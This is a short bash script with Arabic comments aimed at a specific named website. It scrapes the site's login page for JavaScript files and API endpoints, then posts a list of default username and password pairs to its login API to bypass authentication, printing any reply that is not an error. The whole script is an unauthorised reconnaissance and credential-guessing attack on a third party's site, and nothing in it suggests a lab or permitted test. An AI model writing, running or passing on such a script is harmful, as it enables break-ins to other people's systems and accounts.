#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. البحث عن ملفات JS داخل صفحة login.php ==="
curl -s -A "Mozilla/5.0 (Linux; Android 10)" "$SITE/login.php" | grep -oE 'src="[^"]+\.js[^"]*"' | cut -d'"' -f2 | sort -u

echo -e "\n=== 2. استخراج الـ API الحقيقي من ملفات الجافاسكربت ==="
# غالباً السكربت اللي يمسك الفورم يكون مدمج أو في ملف خارجي
curl -s -A "Mozilla/5.0 (Linux; Android 10)" "$SITE/login.php" -o login.html
# نبحث عن أي روابط api أو fetch أو ajax
grep -oE '(fetch|url|action|location)\s*[:=]\s*["'\''][^"'\'']+["'\'']' login.html | head -10
grep -oE 'api/[a-zA-Z0-9_/]+' login.html | sort -u

echo -e "\n=== 3. محاولة تجاوز المصادقة ببيانات افتراضية ==="
# نجرب أدمن/أدمن أو أدمن/123456
for cred in "admin:admin" "admin:123456" "admin:password" "administrator:admin"; do
    USER=$(echo $cred | cut -d: -f1)
    PASS=$(echo $cred | cut -d: -f2)
    echo "--- تجربة: $USER / $PASS ---"
    RESP=$(curl -s -X POST -A "Mozilla/5.0" "$SITE/api/login.php" -d "username=$USER&password=$PASS")
    if [[ "$RESP" != *"error"* ]] && [[ "$RESP" != *"Invalid"* ]] && [ -n "$RESP" ]; then
        echo "رد مختلف: $RESP"
    fi
done
